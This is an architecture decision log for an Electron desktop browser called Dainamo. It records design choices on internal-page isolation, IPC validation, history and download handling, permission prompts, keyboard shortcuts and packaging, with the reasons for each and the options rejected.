# Architecture decision log

Append-only. Each entry records what was decided, why, and what was rejected. To change a
decision, add a new entry that supersedes the old one. Do not edit history.

---

### D-001 — Toolchain: electron-vite + Vite + React + TypeScript 6.0 (2026-11-29)

**Decision:** Use `electron-vite` to build the main, preload and renderer bundles from one
config. Pin TypeScript to **6.0.x**.

**Why:** electron-vite handles the three Electron build targets, HMR for the renderer and
correct CJS output for sandboxed preloads. TypeScript 7.0 (the native port) is the current
`latest`, but `typescript-eslint` 8.x only supports TypeScript `<6.1`.

**Revisit:** when typescript-eslint supports TypeScript 7.

**Rejected:**

- Electron Forge + Vite plugin: less mature Vite integration.
- Hand-rolled Vite configs: more maintenance for no benefit.

---

### D-002 — Internal pages are `dainamo://` documents loaded in tab views (2026-11-29)

**Decision:** New tab, settings, history, bookmarks and downloads are served from a
privileged custom scheme and load in the tab's own `WebContentsView`.

**Why:** It keeps one navigation history per tab, so back/forward between the new-tab page
and websites works like other browsers. It also matches how Chromium treats `chrome://`.

**Safeguards:**

- The preload exposes its API only on `dainamo:` pages.
- Main verifies `senderFrame` origin and host for every channel.
- Navigation guards block web-initiated navigation and framing into `dainamo://`.

**Rejected:** rendering internal pages inside the browser UI and hiding the tab view. It is
simpler, but it breaks back/forward and session history.

---

### D-003 — Main process owns tab state and content layout (2026-11-29)

**Decision:** TabManager in main is the single source of truth. Renderers send intents and
mirror coalesced state snapshots in Zustand. Main computes view bounds from window size
plus renderer-reported insets.

**Why:**

- Tab lifecycle, session restore, shortcuts and (later) agents all act on tabs from the
  main process.
- Computing bounds in main avoids a frame of lag on resize.

---

### D-004 — Storage: built-in `node:sqlite` (2026-11-29)

**Decision:** Use `node:sqlite` `DatabaseSync` from Electron's bundled Node.

**Why:**

- No native addon to rebuild per Electron version and platform.
- A spike on Electron 45.5 (Node 24.22.3) confirmed WAL mode works, `sqlite-vec` 0.1.9
  loads via `loadExtension`, and vec0 KNN queries work, with no experimental warnings.

**Risks:**

- The API is younger than `better-sqlite3`.
- `sqlite-vec` ships a per-platform loadable library, which must be `asarUnpack`ed.

**Mitigations:**

- Repositories sit behind async interfaces.
- `better-sqlite3`'s API is nearly identical, so swapping is cheap.

---

### D-005 — Typed IPC contract with runtime validation (zod) (2026-11-29)

**Decision:** Define every channel in one shared contract with a zod schema and a list of
allowed surfaces. Preloads expose per-domain façades, never raw `ipcRenderer`.

**Why:** Compile-time types do not protect against a compromised renderer. Runtime
validation plus sender policy does. zod is the one extra runtime dependency this justifies.

---

### D-006 — Agent automation via in-process CDP (2026-11-29, design only)

**Decision:** Future browser tools use `webContents.debugger` and never
`--remote-debugging-port`.

**Why:** No network-exposed debugging surface. CDP access is scoped per tab and mediated by
the main-process tool layer.

---

### D-007 — System UI font, no bundled web fonts (2026-11-29)

**Why:** It looks native on each OS, starts faster and adds no font licensing to track.
Revisit if cross-platform visual consistency becomes a priority.

---

### D-008 — npm install scripts denied by default (2026-11-29)

**Decision:** Keep npm 11's install-script allowlist (`allowScripts` in `package.json`).
`fsevents` is denied; its prebuilt binary works without a build step. Electron 45 downloads
its binary lazily on first run, so it needs no install script either.

**Why:** Install scripts are a common supply-chain attack path. Each approval should be a
reviewed decision.

---

### D-009 — Brand assets are generated, not hand-edited (2026-11-29)

**Decision:**

- The logo SVGs come from a parametric generator (`scripts/brand/generate-logo.py`), whose
  geometry was fitted to the original emblem.
- PNG icons are rendered from the app-icon SVG with Electron (`npm run brand:icons`).
- The original PNG is kept as `resources/brand/dainamo-logo-source.png` for reference.

**Why:** The source PNG has noise left over from background removal, and its pixels can't
be scaled cleanly. A generator keeps the mark exact and reproducible.

---

### D-010 — Browser UI served from `dainamo://ui` in its own protocol zone (2026-11-29)

**Decision:** In production the browser UI loads from `dainamo://ui/` in the default
session, not from `file://`. The `dainamo` scheme is registered separately per session:

- The default session serves only the `ui` host.
- `persist:browsing` serves only internal page hosts.

**Why:**

- One protocol handler can set real response headers for every first-party page. That
  includes `frame-ancestors` and CORP, which a `<meta>` CSP cannot express.
- Splitting zones by session means tabs cannot load the browser UI document at all.

**Rejected:** `loadFile` for the UI. It is simpler, but has no response headers and gives
`file://` origin semantics.

---

### D-011 — IPC responses use a result envelope (2026-11-29)

**Decision:** Every invoke handler returns `IpcResult<T>`. Preloads unwrap it, and failures
reject in the renderer as `[code] message`.

**Why:**

- Errors thrown across `ipcMain.handle` arrive as opaque strings and can leak internal
  details, such as file paths in messages.
- The envelope gives renderers stable error codes. Main keeps the full error in its log.

---

### D-012 — Window Controls Overlay on every platform (2026-11-29)

**Decision:**

- Use `titleBarStyle: "hidden"` with `titleBarOverlay` on macOS, Windows and Linux.
- Draw the strip inside the `env(titlebar-area-*)` rectangle.

**Why:** One layout mechanism for all platforms instead of hard-coded traffic-light and
caption-button insets. Verified on macOS (rectangle x = 88 px).

**Not yet verified:** Linux desktop environments. A fallback to custom React window
controls stays possible.

---

### D-013 — Gate `dainamo://` requests by requesting frame (2026-11-29)

**Context:** The independent M1 security review showed that a web page could load
`dainamo://` stylesheets and scripts, and could use load/error events as an existence
oracle. Chromium does not enforce `Cross-Origin-Resource-Policy` for custom schemes, and
the protocol handler receives no `Origin` or `Sec-Fetch-*` headers. In development, the
same path reached the Vite dev server's middleware.

**Decision:**

- A `webRequest.onBeforeRequest` gate on the browsing session lets subresources through
  only when the requesting frame is a `dainamo://` page.
- Top-level documents pass through to the navigation policy.
- Frameless requests are refused.
- The dev proxy forwards only an allowlist of path prefixes.

**Consequences:**

- Main-process code cannot `session.fetch()` internal pages from the browsing session.
  It has no need to.
- Future features that need `webRequest.onBeforeRequest` on that session must compose
  with this gate rather than replace it. Electron allows one listener per session.

---

### D-014 — Popups are adopted into tabs, keeping `window.opener` (2026-11-30)

**Context:** Sign-in and payment flows open a popup and talk to it through
`window.opener` / `postMessage`. If a popup were opened as a fresh tab loading the same URL,
that link would break. A native popup window would break the one-window-many-tabs model and
the inset layout.

**Decision:**

- For web pages, the window-open handler returns `allow` with `createWindow`, which wraps
  the Chromium-created guest webContents in a new `WebContentsView` tab. The view is created
  with `secureWebPreferences()`, because Electron applies `preload` and `safeDialogs` from
  the adopting view and not from `overrideBrowserWindowOptions` (verified experimentally in
  Electron 45).
- Popups from internal pages are denied, and their http(s) targets reopened as plain tabs
  with no opener.
- Popups are rate-limited per popup chain and per window, because Electron offers no popup
  blocker or user-gesture signal.

**Consequences:**

- `createWindow`'s `webContents` option is untyped in Electron's typings, so it is narrowed
  at runtime.
- Without a user-gesture signal, the rate limit also applies to user modifier-clicks. A
  burst of more than two link opens in a second is dropped and logged.
- Sizing features (`width=`, `height=`) are ignored.

---

### D-015 — Closing the last tab closes the window (2026-11-30)

**Context:** The window either closes with its last tab or replaces it with a new tab.

**Decision:** Close the window, as Chrome, Edge and Firefox do by default. On macOS the app
keeps running, and the Dock icon reopens a window.

**Consequences:** "Reopen closed window" belongs with session restore (M7).

---

### D-016 — Address-bar hosts default to https:// with no automatic http:// fallback (2026-11-30)

**Context:** Typed `example.com` needs a scheme. Chrome tries `https://` first and silently
falls back to `http://` on failure, a fallback that weakens security.

**Decision:**

- Public `host.tld` input becomes `https://`.
- Local hosts (localhost, IP literals, `.local`, single labels with a port) become
  `http://`.
- A failed https load shows the error panel. The user can type `http://` explicitly.
- Bare `word.word` input is treated as a host (no public-suffix list), and the address-bar
  hint shows "Go to …" before Enter is pressed.

**Consequences:**

- http-only sites need an explicit `http://`.
- Inputs like `node.js` navigate instead of searching. Typing a space or a leading `?`
  forces a search.

---

### D-017 — External-app confirmation is a browser-UI prompt bar (2026-11-30)

**Context:** Pages may link to `mailto:`, `tel:` and similar schemes. Opening them must need
user consent, and a page must not be able to spoof or flood the prompt. Native message
boxes are modal per window and can't be tested in e2e.

**Decision:**

- The tab records the request (`TabState.externalRequest`), and the browser UI shows a
  prompt bar between the toolbar and the content area.
- The URL itself stays in the main process; the UI sees only the scheme, the app name and
  the requesting origin.
- One pending request per tab, a 3 s cooldown after either answer, and the request is
  dropped when the page navigates.
- "Open" ignores activation for 750 ms after the prompt appears or the window's focus
  changes, and ignores clicks whose press began earlier. This defends against
  clickjacking, which the independent M3 review demonstrated.

**Consequences:** The same prompt-bar pattern is reused for permission prompts in M9.

### D-018 — Unreadable profiles are moved aside; newer profiles are refused (2026-11-30)

**Context:** The profile database can be damaged (disk errors, crashes during a copy) or
written by a newer Dainamo whose schema this version does not know.

**Decision:**

- If SQLite reports the file as corrupt or not a database while opening, migrating or
  doing the startup reads (settings, favicon pruning), the file and its `-wal`, `-shm` and
  `-journal` companions are renamed to `dainamo.db.corrupt-<timestamp>`. A fresh profile is
  created and the error is logged. The old file is kept for recovery.
- If `user_version` is newer than the newest migration, nothing is changed: the app shows
  an error dialog and quits. Downgrading would silently lose or corrupt data.

**Consequences:** A corrupt profile costs the user their settings and favicons (and later
history and bookmarks) rather than leaving the browser unusable. Recovery is silent for
now; telling the user matters once history and bookmarks are stored (M5). A UI for recovering
from a `.corrupt-*` file is not planned for Phase 1. Corruption that only shows up in later
queries surfaces as logged errors, not a reset.

### D-019 — Favicons are served per internal host, keyed by page URL (2026-11-30)

**Context:** History, bookmarks and new-tab shortcuts (M5, M6) need icons for many pages.
Internal pages' CSP allows images only from `'self'` and `data:`, and every internal
response is `Cross-Origin-Resource-Policy: same-origin`. The plan sketched a separate
`dainamo://favicon/` host.

**Decision:** Every internal page host serves `/_favicon?url=<page URL>` from the favicon
store, so icons are same-origin for the page that shows them. The browser UI keeps
receiving tab icons as `data:` URLs in `TabState`. In development it is served by the Vite
dev server, which cannot reach the store.

**Consequences:** There is no separate favicon origin to protect or allow in CSPs. Lookup
is by page URL, which is what history and bookmark rows have. An icon the store lacks is a
404, and the page shows a fallback.

### D-020 — The bookmark editor is a bar, and star state lives in TabState (2026-11-30)

**Context:** The address bar's star opens an editor for the bookmark's name. A DOM popover
under the star would be hidden by the tab's native view, which paints above the browser UI.
The star must also reflect bookmarks changed elsewhere (another window, the bookmarks page),
and Cmd/Ctrl+D must work while the page has focus.

**Decision:**

- The editor is a bar between the toolbar and the content area (as the external-app prompt,
  D-017). The content view shrinks while it is open. An overlay `WebContentsView` stays
  reserved for address-bar suggestions.
- `TabState.isBookmarked` is computed by main from an in-memory set of bookmarked URLs, and
  windows republish their tabs whenever bookmarks change. The UI never asks per URL.
- The star and Cmd/Ctrl+D both call `bookmarks:bookmark-tab`: bookmark the tab's page if it
  has no bookmark yet, then edit it (as Chrome does). Removing is a button in the editor.
- Cmd/Ctrl+D is an application-menu accelerator until M9's command registry; the menu sends
  the active tab id so the UI does not act on a stale snapshot.

**Consequences:** Opening the editor moves the page down by the bar's height. Focus stays in
the browser UI after Done. The accelerator was triggered through the menu item in e2e, not
through a real keypress.

### D-021 — History is stored per page URL without fragments or credentials (2026-11-30)

**Context:** History is the most sensitive browsing data the browser keeps, and the favicon
store's page map is history too (D-019). Fragments can carry OAuth tokens, credentials can
be typed into URLs, and single-page apps change URLs without new documents.

**Decision:**

- Pages are keyed by `historyUrlOf()`: http(s) only, no credentials, no fragment, query
  kept. This is the favicon store's page key, so deleting a page's history also deletes its
  favicon link (bookmarked pages excepted).
- Every main-frame commit is a visit, including pushState navigations; fragment-only
  changes are not.
- The history list shows visits; back-to-back visits to the same page collapse into one row,
  and removing a row removes exactly those visits. Ranges are cleared by visit time, measured
  in main.
- Visit and bookmark ids are `AUTOINCREMENT`, so stale pages never hit reused ids.

**Consequences:** `page#a` and `page#b` are one history entry. History has no expiry yet
(Chrome keeps 90 days); revisit with session restore and the settings page's clear-data
section (M7–M8). Search is a `LIKE` scan until Phase 5 adds full-text search.

### D-022 — History is bounded per tab and expires after 90 days (2026-11-30)

**Context:** A review of M5 found that any page could write unbounded history: a loop of
pushState or replaceState with distinct ~2 MB URLs (Chromium allows 200 per 10 s) took
1.6 s of synchronous main-process time and 840 MB of database per 200 visits. History also
never expired, and search and cursor paging scanned the visit table.

**Decision:**

- URLs longer than 8192 characters (the IPC URL limit, so every stored URL can be opened
  again) are never recorded.
- Each tab's `VisitTracker` coalesces: replaceState updates the visit of the entry it
  replaces; a pushState within 3 s of the previous same-document change replaces that
  change's visit. Past 60 new visits a minute or 600 an hour, a commit replaces the tab's
  last visit instead of adding one. These limits are far above normal browsing and keep a
  hostile page to a few thousand small rows a day per tab.
- Visits older than 90 days (Chrome's default) are deleted at startup, together with the
  favicon links of pages that leave history.
- A history-page row is deleted by its newest visit id, day start and search text: main
  deletes the run however far it extends past the loaded page (replaces a list of ids).
- When a URL loses its last bookmark, its favicon link is forgotten unless the page is in
  history.

**Consequences:** Fast single-page-app navigation (several URL changes within 3 s each)
keeps only the last URL of the burst. Expiry runs only at startup, so a browser left open
for weeks keeps older visits until the next launch. The retention period is not
configurable yet (settings, M8). This supersedes D-021's "no expiry yet".

### D-023 — New-tab shortcuts: defaults installed by the migration, 24 at most (2026-11-30)

**Context:** The new-tab page ships a default set of shortcuts (YouTube, GitHub, Reddit, X).
A user who deletes them must not get them back on the next launch, and pages must not be
able to grow the list without bound.

**Decision:**

- Migration `004_shortcuts.sql` creates the table and inserts the defaults. A migration runs
  exactly once per profile, so the schema version is the "defaults installed" marker; no
  separate flag can drift from the data.
- At most 24 shortcuts (checked in the insert transaction), titles of at most 64
  characters, http(s) URLs only, normalised by the shared `shortcutUrlOf()` (`github.com`
  → `https://github.com/`, credentials dropped).
- Tiles never fetch anything to decorate the page: they show the favicon store's icon for the
  URL, or a letter tile tinted by host. No third-party logos are bundled (trademarks).
- Only shortcuts the user chose keep their favicon links when history is cleared, as
  bookmarks do. A `user_chosen` column is 0 for the migration's defaults and becomes 1 when
  the user adds a shortcut or changes a default's URL (renaming does not count). Otherwise a
  default tile would keep a visited site's icon after "clear all history" while unvisited
  defaults show letters, revealing visits the user never chose to save.

**Consequences:** Changing the default set later needs a new migration and only affects new
profiles. A profile recreated after corruption (D-018) gets the defaults again. Default
shortcuts show letter tiles until the user visits those sites, and again after history is
cleared.

### D-024 — The wallpaper is served same-origin at dainamo://newtab/\_wallpaper (2026-11-30)

**Context:** The plan sketched a `dainamo://wallpaper` host. Internal responses carry
`Cross-Origin-Resource-Policy: same-origin` and a CSP of `img-src 'self' data:`, so another
host would need exceptions (the same reasoning as D-019 for favicons). The user decided the
browser ships no bundled wallpaper.

**Decision:**

- The image is served at `/_wallpaper` on the `newtab` host only, with a sandbox CSP and
  `nosniff`. The page asks for `?v=<version>`; when that is the current version the
  response is `private, max-age=31536000, immutable`, otherwise `no-cache`.
- The image file in `<userData>/profile/wallpaper/` is the only wallpaper state: its
  existence means there is one. The version is a hash of its bytes (16 hex characters),
  cached in memory against the file's inode, size, mtime and ctime so an unchanged file is
  not rehashed. Timestamps alone repeat (same millisecond, or 1–2 s granularity on FAT and
  network file systems). No metadata is stored in settings, so they cannot disagree.
  `newTab.showWallpaper` only shows or hides it.
- Main opens the file dialog and validates the file by magic bytes (PNG, JPEG, WebP, AVIF;
  15 MB); the page never supplies a path. Choosing an image turns the wallpaper on.
- The default background is the dark theme; nothing is bundled.

**Consequences:** No separate origin to protect. The settings page (M7) cannot show a
preview without another same-origin route or a channel; add one then if needed. Windows may
refuse the rename while another process holds the old image open (untested).

### D-025 — Settings channels are narrow, and settings reuses the new-tab customization (2026-11-30)

**Context:** M7 adds `dainamo://settings`, which needs to read and write every setting, pick
a downloads folder, clear browsing data, and show the new-tab page's toggles and wallpaper.
Main must stay the only writer of validated settings, and other renderers must stay in step.

**Decision:**

- General channels for `dainamo://settings` only: `settings:get-all`, `settings:set {key,
value}` (key from an explicit `PAGE_SETTABLE_SETTING_KEYS` enum; value validated by the
  key's schema in main), `settings:reset {key}`, `settings:choose-download-directory` and
  `settings:clear-browsing-data`.
- `downloads.directory` is not page-settable: only main's native folder dialog sets it, so
  no renderer ever supplies a path. `appearance.theme` accepts only `dark` until a light
  theme exists.
- Settings changes are pushed, not polled: `settings:changed` (full snapshot) to settings
  pages and `search:engine-changed` to browser UIs, each target's surface resolved like an
  IPC sender's. The address-bar hint therefore switches without a reload.
- The settings page's New tab section shows its three switches as ordinary settings (so
  they follow `settings:changed`), and reuses `newtab:get-preferences`,
  `choose-wallpaper` and `remove-wallpaper` (open to `settings` too, with
  `set-preference`) for the wallpaper image instead of duplicating them as `settings:*`
  channels. `newtab:navigate`, shortcuts and the wallpaper image stay new-tab only.
- Main-process file dialogs are limited to one per window (not per tab or per channel), so
  two pages of a window cannot stack dialogs.
- `pages:open-url` is open to settings for the About section's project link.
- "Clear browsing data" clears history by time range, but cookies, site data and caches for
  all time (Electron's `Session.clearData` has no time filter); the dialog says so. Only the
  `persist:browsing` session is cleared.
- The project URL (`src/shared/project.ts`) is a placeholder, like the bundle id, to confirm
  before M10. The license text is bundled at build time; nothing is fetched.

**Consequences:** Tests that used `dainamo://settings` as "another internal page" for
new-tab and page channels now use `dainamo://downloads`. Startup and download settings are
stored and labelled WIP until M8 reads them. A background new-tab page still refreshes its
engine and toggles only when it becomes visible.

### D-026 — Session restore saves URLs and titles only, lazily restored (2026-11-30)

**Context:** M8 restores tabs with their back/forward history after a restart or crash, and
reopens closed tabs. Electron's `navigationHistory.getAllEntries()` also returns each
entry's `pageState` (Chromium's serialized form and scroll state).

**Decision:**

- A tab is saved as its entries (URL, title) and current index; `pageState` is dropped, so
  form contents and other page state never reach the profile. Restore works without it
  (verified in Electron 45); only scroll and form state are lost.
- Entries are filtered like openable URLs (http(s), `about:blank`, internal pages),
  credentials are stripped, and a tab keeps at most 50 entries around its current one.
- The session is stored only while `startup.behavior` is `restore`. Switching to "Open a
  new tab" deletes it, so a profile never holds a session the user did not ask for.
- A save is scheduled only when a window's tab order, active tab, or a tab's URL, title or
  back/forward availability changes (not for spinners, icons or audio), and saves are
  throttled to one a second (not debounced, so continuous navigation still saves). At
  `before-quit`, and when the last window starts closing, the session is written and
  frozen: windows close before `will-quit`, and their closing must not save an empty
  session. Opening a window unfreezes it. Closing the last _tab_ (D-015) does save an empty
  window list: the user closed the tabs.
- Only the active tab of each window loads at startup; others are `UnloadedTab`s without
  webContents until activated. The restored load does not count as a history visit; any
  other navigation before it commits (typed URL, Back, Stop, a failure) ends that
  exemption.
- Reopen closed tab uses one app-wide, in-memory stack of 25 tabs (not per window, so a tab
  whose closing closed its window can still be reopened, in a new window on macOS). Tabs
  closed together with their window are not pushed. Deleting history updates it (D-029).

**Rejected:** saving `pageState` (privacy; the profile would hold form data); saving the
session regardless of the setting; restoring every tab eagerly (startup cost and network
requests from tabs the user may never look at); a per-window stack.

### D-027 — Downloads: partial names, marked as downloaded, never opened, pages act by id (2026-11-30)

**Context:** M8 handles `will-download`. Electron requires the save path to be set
synchronously in the event, or it shows its own dialog that bypasses the per-window dialog
guard (and cannot be stubbed in tests). With `setSavePath`, Chromium writes straight to
that path and sets no macOS quarantine attribute or Windows Mark-of-the-Web.

**Decision:**

- The save path is always set synchronously, to a partial file: `<final name>.dainamo-partial`
  next to the final name, or (in "ask where to save" mode) `<profile>/downloads-pending/<uuid>`
  while the guarded native save dialog is open. On completion the file is marked and moved
  to its final name; a cancelled or failed download's partial file is deleted, and so are
  those of downloads still running at quit. At startup, partial files of rows a crash left
  `progressing` are deleted (rows become `interrupted`) and the pending folder is emptied.
  A cut-off download therefore never looks like a complete file. The suffix differs from
  Chrome's `.crdownload` and Firefox's `.part`, so cleanup never touches their files.
- **Marking:** before the file gets its final name it receives `com.apple.quarantine`
  (`0081;<hex time>;<app name>;<UUID>`, via `/usr/bin/xattr` with `execFile`, no shell) on
  macOS, or the `Zone.Identifier` stream (`ZoneId=3`, the credential-free http(s) URL or
  `about:internet`) on Windows; it is marked again if it had to be copied to another file
  system. Linux gets nothing (no common convention). If marking fails the download still
  completes and the failure is logged as an error: deleting the file would lose what the
  user asked for, and the file is no more dangerous than one from a browser without
  marking. The source URL is not put in the macOS attribute (the attribute has no URL
  field; the URL would go to the LaunchServices quarantine database, which we don't write).
- **Never overwrite** a file, with one exception: a path the user picked in the save dialog
  where a file already existed at that moment, since the OS dialog asked them to confirm
  replacing it. That replace is a `rename` (atomic), or across file systems a copy to a
  temporary name in the target folder renamed over it. A file that appears at a picked
  path after the dialog, or at a default-folder name while downloading, is never replaced;
  the download gets a numbered name. Server-suggested names are sanitized in main.
- **Save dialogs** queue one at a time per window, at most 3 waiting per window (further
  downloads from that window are refused); dialogs of different windows don't wait on each
  other. If the guard refuses the dialog because another file dialog is open on the window,
  the download is cancelled.
- There is no "open file" action and nothing opens automatically; "show in folder" is the
  only way out of the browser. Revisit with dangerous-type warnings.
- Download channels belong to `dainamo://downloads`; requests carry an id, and main uses the
  path it stored. The browser UI gets only an aggregate summary for the toolbar button.
- Interrupted downloads are not resumed across restarts. History keeps at most 1,000 rows;
  URLs are stored without credentials, `data:` URLs as the scheme only.

**Rejected:** letting Electron show its own save dialog (unguarded, untestable);
`setSaveDialogOptions` (same dialog); writing under the final name (a crash leaves a
truncated file that looks complete); deleting a download whose marking failed; always
numbering a picked path even after the OS confirmed the replace (the user would find
`name (1)` after saying "Replace"); an "open" button (executes untrusted files with no
type warnings or reputation checks).

### D-028 — A per-tab budget for downloads a page starts on its own (2026-11-30)

**Context:** Electron has no download limiter (Chrome has one, which asks "This site is
trying to download multiple files"), and `will-download` does not say whether a user gesture
started the download. A page could start downloads in a loop: in normal mode filling the
folder with `x (1)` … `x (999)`, in ask mode queueing dialogs and pending files.

**Decision:** each tab has a budget (`src/main/downloads/download-budget.ts`): one download
when the tab opens or the user loads a URL in it (address bar, internal-page links), and up
to three after each user action in its page (mouse down, key down, touch start or tap, from
the webContents `input-event`). Page-initiated loads do not refill it, so a page reloading
itself gains nothing. A download over budget is cancelled with `event.preventDefault()`
before anything is written, and logged. Only tabs download: webContents that are not a tab
get no downloads.

**Consequences:** a page that legitimately downloads more than three files per click (a
"download all" button) gets three; there is no prompt to allow more until the permissions
panel (M9) can host one. Blocked downloads are not shown in the downloads list.

**Rejected:** a time-window rate limit like the popup limiter (a slow loop still fills the
disk); per-origin limits (one tab is what a user sees misbehave).

### D-029 — Deleting history also deletes it from back/forward lists and closed tabs (2026-11-30)

**Context:** with session restore, back/forward entries of open tabs are written to the
profile. Clearing history used to leave them there (and in the closed-tab stack) until the
next save.

**Decision:** the history service announces pages the user deleted (a history-page row, a
time range, or everything; not retention expiry). Open tabs (loaded and unloaded) remove
the back/forward entries of those pages (by history URL, ignoring the fragment), keeping
the current entry, as Chrome does; "everything" keeps only the current entries. The closed
tab stack drops those entries and any closed tab whose current page was deleted. The
session is then rewritten at once. A page visited both inside and before a cleared range
stays in history, so its entries stay too.

**Consequences:** the downloads list is separate from browsing history: it is cleared from
`dainamo://downloads` ("Clear list", "Remove from list"), not by Settings → Clear browsing
data. Internal pages in back/forward lists are kept for partial deletions.

### D-030 — One command registry; shortcuts dispatched from `before-input-event` and reserved (2026-11-30)

**Context:** until M8 shortcuts were menu accelerators. The plan asks for shortcuts that
work while page content has focus and that a page cannot take over. Menu accelerators
alone give no single place to decide which keys a page may keep, give each binding to one
menu item only (no F6 and Cmd+L for the same command), and in development builds the
Develop menu's Reload (Cmd/Ctrl+R) reloaded the browser UI instead of the tab. In e2e
tests, keys sent with `webContents.sendInputEvent` never reached menu accelerators.

**Decision:** `src/main/commands/` holds typed command definitions (id, label, bindings
per platform, repeats, pass-through), a registry that runs them, the native menu built from
them, and a dispatcher on `before-input-event` of every webContents a window owns: the
browser UI and every tab view, adopted popups included. A key-down that matches a command
runs it and is consumed with `preventDefault()`, so the page neither sees nor can block it.
Only Esc (stop) passes through to the page. Keys that are not bindings (Cmd/Ctrl+F, S, P,
editing keys) reach the page. The M5–M8 menu items (bookmark, settings, history,
downloads, reopen closed tab) moved onto the registry.

**No double firing:** Electron documents that `preventDefault()` in `before-input-event`
also suppresses menu shortcuts; when no webContents of ours has focus the menu accelerator
runs the command instead. As a belt-and-braces guard, the registry drops a menu-accelerator
run of a command that ran from the keyboard less than 300 ms earlier. This rests on
Electron's documented behavior and the registry's unit tests only: e2e keys come from
`sendInputEvent`, which never reaches menu accelerators, so the e2e "one press, one tab"
checks cannot catch a menu double-fire.

Keys pressed during an IME composition are left to the input method. Only back/forward,
tab cycling and zoom repeat while a key is held; Close Tab and everything else run once per
press (a held Cmd+W must not close every tab and then the window).

**Consequences:** sites lose reserved combinations (for example Google Docs' Cmd+Shift+.
font size, see D-031). Keys are matched by key value, then physical key, so layouts work
without per-layout tables. Commands carry no data from the page.

**Rejected:** menu accelerators only (see context); `globalShortcut` (system-wide, steals
keys from other apps); a key listener in a page preload (web content has no preload).

### D-031 — Shortcut table resolutions (2026-11-30)

**Decision:** the plan table as written, with these resolutions:

- **Toggle AI sidebar = Cmd/Ctrl+Shift+.** (confirmed). It clashes with no Chrome or Safari
  shortcut and with no macOS system shortcut while a browser window is focused (Finder's
  "show hidden files" applies only in Finder and file dialogs). Known page conflict: Google
  Docs uses it to increase font size; Docs users can use Format › Text instead. Matching
  uses the physical Period key, since Shift+. types `>` on US layouts.
- **History:** Cmd+Y and Cmd+Shift+H on macOS; **Ctrl+H** on Windows/Linux, not Ctrl+Y,
  which is redo there (as in Chrome).
- **Back/forward:** Cmd+[ / Cmd+] are macOS-only; Windows/Linux use Alt+← / Alt+→ (Ctrl+[
  is not bound).
- **Extras, as in Chrome:** Cmd+Shift+[ / ] (macOS) and Ctrl+PageUp/PageDown
  (Windows/Linux) for previous/next tab; Ctrl+F5 and Shift+F5 hard reload; zoom also on
  Cmd/Ctrl+Shift+=, Cmd/Ctrl+Shift+-, and the numeric keypad's +, - and 0.
- **Repeat while held:** zoom, tab cycling and back/forward; everything else runs once per
  press.
- AltGr arrives as Ctrl+Alt on Windows, so Ctrl shortcuts require Alt to be up.

### D-032 — Permission prompts: promptable set, per-origin memory and the iframe policy (2026-11-30)

**Context:** M1 denied every permission. Sites need location, notifications and media.

**Decision:** geolocation, notifications, camera and microphone are prompted, the rest
stays denied. Only secure top-level origins (https, http on loopback) may ask. A prompt
bar per tab, above the content area, shows the origin with Block and Allow (Allow uses the
activation delay). Both answers are remembered per origin+permission in
`site_permissions` (migration 6, at most 2,000 rows) and listed with revoke in Settings →
Privacy. Closing the prompt by navigating is not an answer and is not stored. One prompt
per tab; other requests while it shows are denied. **Iframes:** decisions belong to the
top-level origin; same-origin frames share them, cross-origin frames are denied without a
prompt (Chrome would prompt for the top-level origin when the frame is delegated with
`allow=`; we choose the narrower rule until there is a reason not to). The check handler
returns true only for a stored allow, so it agrees with requests.

**Consequences:** Electron's check handler is boolean, so `navigator.permissions.query`
and `Notification.permission` report `denied` (not `prompt`) before the user has answered;
pages that check first and only then ask will not ask. Embedded maps or video calls in
cross-origin iframes cannot use location or media. "Block" is remembered, so a site
cannot nag; the user unblocks in Settings.

**Hardening (from review):** the prompt shows the origin with the host cut from the left,
so a long deceptive host keeps its registrable end visible. A prompt is dismissed when a
main-frame navigation starts and again when it commits (the leaving page can ask in
between), and an answer only counts while the tab still shows the prompt's origin. Worker
checks without a webContents are answered for notifications only, from a stored allow.
Decisions pruned at the 2,000-row cap are dropped from memory too. Clearing browsing data
does not clear them; Settings → Privacy does.

**Rejected:** one-time ("this time only") answers (more UI than Phase 1 needs); prompting
for cross-origin frames.

### D-033 — The AI sidebar: a global setting, part of the layout insets (2026-11-30)

**Decision:** the sidebar is a browser UI panel on the right, collapsed by default, with
placeholder content marked WIP and no input. Its open state and width (280–560 px, at most
half the window) are settings (`aiSidebar.open`, `aiSidebar.width`) shared by all
windows, so toggling it in one window toggles it in all. Its width is part of the right
layout inset, so the tab view shrinks beside it rather than being covered. The new-tab
page opens it through `newtab:open-ai-sidebar`, which takes no arguments: what the user
typed stays in the page until a real assistant exists.

**Rejected:** per-window state (multiple windows are not exposed in Phase 1); a sidebar in
its own `WebContentsView` (not needed until it renders untrusted model output, which can
then move without changing the insets).

---

### D-034 — Development runs use their own profile directory (2026-11-30)

**Decision:** unpackaged runs (`npm run dev`, `electron .`) store their profile in
`<appData>/Dainamo Browser Dev` instead of Electron's default `<appData>/Dainamo Browser`,
which packaged builds keep. An explicit `--user-data-dir` always wins (e2e and smoke tests).
The switch happens before the single-instance lock, so a development run and an installed
app can also run side by side.

**Why:** the packaged app encrypts cookies (EnableCookieEncryption fuse) and unpackaged
Electron does not, so a shared profile loses cookies once the packaged app has written them;
and a development branch's migrations would make the installed version refuse the profile
as "newer" (D-018).

**Consequence:** existing checkouts' development profile (`Dainamo Browser`) becomes the
packaged app's profile; development.md tells developers to delete or rename it.

**Rejected:** a different `productName` for development builds (it would also change the
app name shown in menus and the Keychain item name); documenting the risk only.

---

### D-035 — Packaging: one TypeScript electron-builder config, fuses in afterPack, unsigned by default (2026-11-30)

**Decision:**

- `electron-builder` (26.x) and `@electron/fuses` (2.x) are devDependencies: the
  packaging tool and the library that flips and reads fuses. The app's runtime
  dependencies are unchanged (`zod` only).
- The config is `electron-builder.config.ts` (passed with `--config`), so it is
  typechecked and linted like other config files, can import `APP_ID` and the fuse table,
  and can choose signing from the environment.
- Fuses are flipped in `afterPack` with the project's own `@electron/fuses` in strict mode
  (every fuse must be set), not with electron-builder's `electronFuses` option: that uses
  an older bundled copy (1.8) and cannot vary a fuse per platform. The asar integrity fuse
  (`EnableEmbeddedAsarIntegrityValidation`) is on for macOS and Windows only, where
  Electron implements it.
- Builds are unsigned unless `DAINAMO_SIGN=1`. Unsigned macOS builds set
  `mac.identity: null` (so a developer certificate in the keychain is never picked up
  silently) and are ad-hoc re-signed by the fuse step, which Apple silicon requires.
  With `DAINAMO_SIGN=1`, `forceCodeSigning` is on, the hardened runtime uses
  `build/entitlements.mac.plist`, and notarization runs when Apple credentials are set.
- `publish: null` and `--publish never`: nothing is uploaded.
